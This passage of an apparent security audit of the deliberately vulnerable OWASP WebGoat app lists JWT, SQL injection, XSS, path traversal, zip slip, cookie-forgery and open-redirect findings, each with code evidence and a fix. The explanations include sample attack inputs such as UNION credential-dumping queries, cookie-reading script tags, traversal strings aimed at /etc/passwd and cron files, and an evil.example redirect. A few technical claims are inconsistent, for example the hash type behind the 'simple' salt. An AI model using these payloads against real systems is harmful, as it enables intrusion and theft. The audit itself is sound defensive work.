- **Explanation**: The HS256 signing key is not a real secret: it is one of five hardcoded English words, base64-encoded, and selected with `java.util.Random` (a non-cryptographic, time-seeded PRNG). The key space is therefore at most 5 values, and the selection is reproducible/predictable from the JVM start time. Any attacker who can reach the token endpoint (or simply brute-forces the 5 candidates against a captured token) can forge arbitrary HS256 JWTs, e.g. mint a token with `username=WebGoat` and `Role=["Manager","Project Administrator"]`, and pass the `/JWT/secret` validation at line 63-71, achieving full authentication/authorization bypass. The key is also stored in a `public static` field, so it is exposed to any code in the JVM/classpath. Additionally, `new Random()` should be replaced with `SecureRandom` and the key with a high-entropy value stored outside source control.

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: Raw exception messages (including JJWT parser internals, key/algorithm details, and stack-derived context) are echoed back in the HTTP response body. This gives an attacker information about the signing algorithm, expected key format, and library version, materially aiding the key-recovery attack described above. The message should be replaced with a generic error string and details logged server-side only.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded weak JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
...
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
```
- **Explanation**: The HS512 signing secret is a hardcoded, publicly known value (`"victory"` base64-encoded) embedded in the source. Any attacker can read the source (or simply guess the trivial password) and locally craft an arbitrary JWT, e.g. `{"admin":"true","user":"Tom"}`, sign it with HS512 using that key, and send it as the `access_token` cookie. The server accepts it because it verifies with the same hardcoded key, granting full administrative privileges such as resetting all votes (`/JWT/votings`) and impersonating any user. The key is also far too weak/low-entropy for HS512, making offline brute-forcing trivial.

### [MEDIUM] Authentication cookie set without HttpOnly / Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The session/JWT cookie is created without `setHttpOnly(true)` or `setSecure(true)`. Any XSS or malicious script running in the browser context can read `document.cookie` and exfiltrate the bearer token, and the token will be transmitted over plaintext HTTP connections, enabling session hijacking. Combined with the hardcoded key above, a stolen token is also trivially forgeable.

### [MEDIUM] Authorization check via substring match on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```java
if (validUsers.contains(user)) {
...
if (!validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` and `String.contains()` performs a substring test, not an equality test. Any single-character or short substring value (e.g. `"T"`, `"o"`, `"S"`) satisfies the check, so an attacker can log in with a bogus username and obtain a validly signed token that passes the authorization checks in `/JWT/votings` and `/JWT/votings/{title}`. The check should use a set membership test (`Set.of(...).contains(user)`).

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the attacker-controlled JWT header and concatenated into a SQL query without any parameterization or escaping. An attacker can craft a token whose header contains a `kid` such as `' UNION SELECT '<base64 key>' -- ` to inject arbitrary SQL, allowing them to return an arbitrary signing key (e.g., a known/attacker-supplied key) and thereby forge a validly signed JWT for any user (e.g., `username=Tom`), bypassing the authorization check that determines success. It also enables classic boolean/UNION-based data exfiltration from the database. The fix is to use a `PreparedStatement` with a bound parameter for `kid`.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application log in reversible encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File) / CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```java
    public LogBleedingTask() {
      this.password = UUID.randomUUID().toString();
      log.info(
          "Password for Admin: {}",
          Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
    }
```
- **Explanation**: The administrative password for the `Admin` account is emitted to the application log at startup. Base64 is an encoding, not encryption, so any principal able to read the log stream (log aggregation/SIEM users, other tenants in a shared log store, or the log-viewing functionality exposed by the surrounding `LogSpoofing` lesson) can trivially decode it and authenticate as `Admin` against `/LogSpoofing/log-bleeding`. The credential is also stored in a long-lived instance field, so it remains valid for the lifetime of the process. Credentials should never be persisted in logs; they should be stored hashed and only referenced by an opaque identifier.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Log injection / log spoofing bypass — validation performed on a sanitized copy while the raw input is logged
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
}
```
- **Explanation**: The newline is rewritten to the literal string `<br/>` *before* the "is `admin` on its own line?" check, but the value that is actually written to the application log (the raw request parameter, logged by the request-logging filter/servlet) still contains the original `\n` (and unfiltered `\r`). An attacker simply posts `username=foo%0Aadmin` (or `foo\r\nadmin`). After the replacement the check sees `foo<br/>admin`, where `indexOf("<br/>") = 3 < indexOf("admin") = 7`, so the assignment is graded as **success**, while the log file records a genuine newline followed by `admin`. The attacker therefore forges an `admin` entry in the audit log (log spoofing / forging of log records), defeating the very control this lesson is supposed to teach. The sanitization is also incomplete: only `\n` is handled, so a bare `\r` (classic Mac/CR-only or CRLF-trimming log pipelines) still injects a line break into the log. The check must be performed against the raw value that is logged, and the logged value must have CR/LF neutralized (e.g. strip or escape `\r` and `\n`).

### [MEDIUM] Reflected XSS — HTML output only partially filtered
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:28`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
...
return success(this).output(username).build();
```
- **Explanation**: The attacker-controlled `username` is echoed back in the assignment feedback, which is rendered as HTML by the lesson UI (as evidenced by the blocklist of `<p>`/`<div>` and the newly introduced `<br/>` markup). The blocklist is trivially bypassable: `username=<script>alert(document.cookie)</script>` or `<img src=x onerror=alert(1)>` contains neither `<p>` nor `<div>`, so it is returned verbatim in the response body and executed in the victim's browser, enabling session/cookie theft and arbitrary actions in the WebGoat origin. The filter should allow-list plain text (or HTML-escape the output) instead of blacklisting two tags.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash computed with a single fast SHA-256 pass and a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
    protected String genUserHash(String username, String password, String passwordSalt)
        throws Exception {
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
    }
```
- **Explanation**: The user hash is derived with a single iteration of SHA-256 over `password + passwordSalt + username`. SHA-256 is a fast general-purpose digest, not a password hashing function: on modern GPUs an attacker who obtains the stored `userHash` values (e.g. via the missing access control flaw this class is part of, or a database dump) can test billions of password candidates per second. The salt is static and shared across all users, so the same password always yields the same hash and a single rainbow table covers every account; the salt is also short/predictable, and the username is appended in a non-standard order, making the construction vulnerable to length-extension-style and precomputation attacks. There is no work factor (bcrypt/scrypt/PBKDF2/Argon2) and no per-user random nonce. Fix: use a per-user random salt with a memory-hard KDF (Argon2id/bcrypt/scrypt) and a high iteration count, and never expose the derived hash to non-admin views.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded password salts stored in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The salts used to derive password hashes are hardcoded as public constants in the source tree, so they are known to anyone with access to the repository or the compiled artifact. A salt's purpose is to be unique and secret per user; a fixed, published salt means all users sharing a password produce the same hash, enabling precomputation/rainbow-table attacks and cross-user hash correlation. Note that this is intentionally insecure teaching code for the WebGoat "Missing Function Access Control" lesson, so the practical impact is limited to the lab environment.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `addUser` handler performs no authorization check at all — it does not resolve the current user (`@CurrentUsername`) nor verify any role, unlike the sibling `usersFixed()` method which explicitly checks `currentUser.isAdmin()`. Any authenticated (or even unauthenticated, depending on the app's filter chain) caller can POST a JSON body to `/access-control/users` or `/access-control/users-admin-fix` and persist an arbitrary `User` record, including setting privileged fields such as `admin=true` or choosing another user's password/role. This is a classic privilege-escalation / broken access control flaw: an attacker self-registers as an administrator and then uses the admin-only endpoints (e.g. `usersFixed`, which returns all users with the admin salt) to enumerate and control the whole user base.

### [MEDIUM] Unrestricted disclosure of all user records (including password hashes) to any caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The JSON variant of the endpoint returns every user in the repository, serialized as `DisplayUser` objects built with the weak `PASSWORD_SALT_SIMPLE` salt, with no check that the caller is an administrator. Any low-privileged user can retrieve the full user list including password hashes and then perform offline cracking (the "simple" salt indicates a fast/weak hash such as MD5/SHA-1), enabling credential reuse attacks against other accounts. The same issue exists in `listUsers()` (line 33), which exposes all users to the HTML view.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated redirect target
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `redirect:` view name with no allow-list, scheme check, or host validation. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example/phish` (or a protocol-relative `//evil.example`) and the server issues a 302 redirect to the attacker-controlled site. This enables phishing of trusted-domain users, credential harvesting on look-alike pages, and OAuth/SSO token leakage via redirect-based token theft. The endpoint should validate the target against an allow-list of permitted hosts/schemes (or use a safe redirect helper) before issuing the redirect.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal via user-controlled upload destination filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39`
- **CWE**: CWE-22
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
        @RequestParam(value = "fullName", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The controller accepts an attacker-supplied `fullName` request parameter and forwards it, together with the uploaded file, to `ProfileUploadBase.execute(...)`, which builds the target path on disk from that value. No canonicalization, allow-listing, or rejection of `../` sequences is performed at this layer, so a request such as `POST /PathTraversal/profile-upload` with `fullName=../../../../etc/cron.d/evil` (or any traversal sequence) lets the attacker write the uploaded content outside the intended profile directory. The companion `GET /PathTraversal/profile-picture` endpoint then serves files from that same directory, so the traversal can also be used to read arbitrary files. This is the classic WebGoat path-traversal lesson: the fix is to resolve the target path and verify it stays within the base directory (e.g. `Path.normalize().startsWith(base)`) and to derive the filename server-side rather than trusting `fullName`.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile picture upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` comes straight from the client-supplied multipart filename/part name and is never sanitized (no `FilenameUtils.getName()`, no canonical-path containment check before writing). A value such as `../../../../../../tmp/evil.jsp` or `../../../webapps/ROOT/shell.jsp` escapes `uploadDirectory`, and `FileCopyUtils.copy` writes the attacker-controlled content to that resolved path. The `attemptWasMade()` check only *detects* the traversal after the write has already happened (it is used to grade the exercise), so it provides no protection. The result is arbitrary file write outside the intended upload directory, which in a Java web application deployment typically leads to remote code execution (e.g. dropping a JSP/WAR into a served directory) or overwriting configuration/credentials. The same unsanitized `username` value is also concatenated into the directory path at lines 70 and 103, permitting traversal out of the `PathTraversal` folder as well.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via single-pass string replacement
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against directory traversal is a single, non-recursive `String.replace("../", "")`. This is trivially bypassed: an attacker supplies `....//....//....//etc/passwd`; the first occurrence of `../` is removed leaving `../../etc/passwd`, which is then used to build the target file path. Other bypasses include `..\/`, `..%2f` (if decoded later), `..././`, and mixed separators such as `..\..\` on Windows. Because the replacement is applied only once and does not canonicalize the path, the resulting filename escapes the intended upload directory, allowing arbitrary file write (and, via the profile-picture read endpoint, arbitrary file read) outside the WebGoat home directory. The fix should canonicalize the resolved path and verify it stays within the base directory rather than pattern-matching the raw string.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded traversal sequences in `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist is applied to the *raw* query string, while the file path is built from the *decoded* parameter value. `HttpServletRequest.getQueryString()` returns the undecoded string, so a request such as `/PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret` contains neither `..` nor `/` and passes the filter, but `getParameter("id")` decodes it to `../path-traversal-secret`, and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended `cats` directory. The same applies to `%2e%2e%5c` on Windows and to double-encoding. The attacker can therefore read arbitrary files readable by the application process (e.g. `../../../../etc/passwd` → `etc/passwd.jpg`, or the `path-traversal-secret.jpg` planted in the parent directory, which is explicitly served by the block at line 103). The check must be done on the decoded/canonicalized path and the resolved file must be verified to stay inside `catPicturesDirectory`.

### [MEDIUM] Uncontrolled directory listing disclosure on missing file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested picture does not exist, the handler returns the full listing of the parent directory (file names of every entry in the cats directory) to any authenticated user. This is an information-disclosure weakness that also assists the traversal attack by revealing the exact file names present on disk. The error response should be a generic message without filesystem contents.

### [LOW] Non-constant-time comparison of secret hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:84`
- **CWE**: CWE-208
- **Evidence**:
```java
if (Sha512DigestUtils.shaHex(username).equalsIgnoreCase(secret)) {
```
- **Explanation**: `String.equalsIgnoreCase` short-circuits on the first differing character, so the comparison of the SHA-512 hash leaks timing information about the expected value. A `MessageDigest.isEqual`/constant-time comparison should be used for secret verification.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The entry name from the uploaded archive is used directly to build the destination path with no canonicalization or containment check against the extraction directory. A crafted archive containing an entry named `../../../../../../etc/cron.d/evil` (or an absolute path such as `/etc/passwd`) causes `Files.copy` to write outside `tmpZipDirectory`, overwriting arbitrary files writable by the application process (e.g. the user's profile picture, application configuration, or webapp resources) with attacker-controlled content. The fix is to resolve the target path and verify it starts with the canonical extraction directory path before writing. (Note: the same class also resolves the uploaded filename into the temp dir at line 72 without sanitization, allowing traversal of the zip file itself.)

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable, unsigned session cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
...
private AttackResult cookieLoginFlow(String cookieValue) {
  String cookieUsername;
  try {
    cookieUsername = EncDec.decode(cookieValue).toLowerCase();
  ...
  if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
```
- **Explanation**: The `spoof_auth` cookie carries only a reversibly encoded username (`EncDec.encode`/`decode`, i.e. plain Base64-style encoding) with no server-side secret, HMAC/signature, or server-side session identifier. Anyone can craft `spoof_auth=<base64 of "tom">` and the server decodes it, finds `tom` in the `users` map and grants the privileged session (`success(this)`), completely bypassing the password check in `credentialsLoginFlow`. The cookie is also never bound to a session or to any server state, so it can be replayed, shared, or forged by an unauthenticated attacker. The `Secure` flag only protects transport; it provides no integrity guarantee.

### [MEDIUM] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: `setHttpOnly(true)` is never called, so the authentication cookie is readable by client-side JavaScript. Any XSS elsewhere in the application (or a malicious injected script) can read `document.cookie` and exfiltrate the credential, or simply overwrite it with a forged value to escalate privileges. Combined with the unsigned cookie above, script access directly yields full account takeover.

### [LOW] Hardcoded credentials stored in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and plaintext passwords are hardcoded in the source tree, including the privileged `tom` account. If this pattern is copied into a production application, credentials are exposed to anyone with repository access (and to anyone who can read the artifact), and password comparison is done with non-constant-time `String.equals`, enabling timing-based guessing.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Reversible "encoding" used as a security control with no integrity/authentication (cookie forgery)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The scheme is a fully reversible obfuscation (reverse → hex → base64) with no secret key, no MAC/HMAC and no signature. Anyone who obtains one valid encoded value (e.g. their own cookie, or a value leaked in a log/response) can reverse the transformations, recover the trailing `SALT` and the plaintext structure, and then re-encode any arbitrary value (e.g. `admin`, `true`, another user id) to produce a valid-looking token that `decode()` will accept. The only "secret" is a per-JVM random 10-char salt appended to the plaintext, which is trivially recovered from any single sample and provides zero integrity protection. The result is that the client-controlled value can be forged, i.e. broken access control / spoofing of the protected attribute. Additionally `value.toLowerCase()` is applied without a `Locale` argument, so locale-sensitive case folding (e.g. Turkish locale mapping `I` → `ı`) can make `encode`/`decode` non-round-trippable and silently alter the protected value.

### [LOW] Unvalidated input causes unhandled exceptions (denial of service / error-based information leak)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```java
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: `decode()` accepts attacker-controlled cookie data but performs no length or format validation. A short/garbage value (e.g. `Base64.getDecoder().decode("AA==")` → empty string) leads to `decoded.length() - SALT.length()` being negative and `substring` throwing `StringIndexOutOfBoundsException`; non-hex or non-base64 input throws `IllegalArgumentException` from `Hex.decode`/`Base64.getDecoder()`. If the caller does not catch these, a single malformed cookie produces a 500 error / stack trace, which is a cheap remote DoS and may leak internal class paths and implementation details in the error response. A defensive implementation should validate the input (length, charset, hex/base64 format) and return `null`/a controlled error instead of throwing.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL statement and executed with `Statement.executeQuery()` without any parameterization or escaping. An attacker can submit a payload such as `' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to break out of the string literal and read arbitrary data from other tables (e.g. credentials in `user_system_data`), as the in-code comment itself documents. The `unionQueryChecker` regex is only used to tailor the success message and provides no protection. The lesson also reflects the raw query and exception messages back to the client, aiding exploitation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action` request parameter is concatenated directly into the SQL statement executed with `Statement.executeQuery`. An attacker can submit `action_string=' OR '1'='1` to alter the query logic, or use UNION-based injection to extract arbitrary data from the database (e.g. `action_string=' UNION SELECT username, password FROM users--`), since no parameterization or escaping is used.

### [MEDIUM] Reflected XSS through unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw SQL exception message (which embeds attacker-controlled input from the injected query) is embedded into an HTML response without escaping. A crafted `action_string` such as `<script>alert(document.cookie)</script>` triggers a SQL error whose message contains the payload, and the payload is then reflected into the page and executed in the victim's browser, enabling session theft or arbitrary actions in the WebGoat application. The same pattern occurs at line 91 for generic exceptions.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL statement text. Using `PreparedStatement` only parameterizes the `?` placeholder for `login_count`; the concatenated `userid` value is executed as raw SQL. An attacker can submit `userid=0 UNION SELECT ...` (or `1 OR 1=1`) to alter the query, read arbitrary data from the database (e.g. credentials in other tables), or bypass the row-count check that gates the "success" feedback. The same tainted value is also echoed back in the error/success output, leaking the injected SQL.

### [MEDIUM] Reflected XSS through unescaped user input in HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82`
- **CWE**: CWE-79
- **Evidence**:
```java
return success(this)
    .feedback("sql-injection.5b.success")
    .output("Your query was: " + queryString.replace("?", login_count))
```
- **Explanation**: `queryString` embeds the attacker-controlled `userid` parameter, and it is written into the response `output` as raw HTML (the same pattern appears on lines 57-61, 89-90, 97, 104, 113-114). If the client renders this output as HTML, a payload such as `userid=<script>alert(document.cookie)</script>` executes in the victim's browser, enabling session theft or arbitrary actions in the WebGoat application context. The value should be HTML-encoded before being included in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `Statement.executeQuery`. An attacker can inject arbitrary SQL, e.g. `name=' OR '1'='1' --`, bypassing the `auth_tan` check and dumping arbitrary data from the database (other employees' records, credentials, etc.). The same unsanitized value is also written into the `access_log` table by `log()` (line 137-142), enabling a second-order injection through the log table.

### [MEDIUM] Reflected XSS in assignment feedback output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
```java
table.append("<td>" + results.getString(i) + "</td>");
```
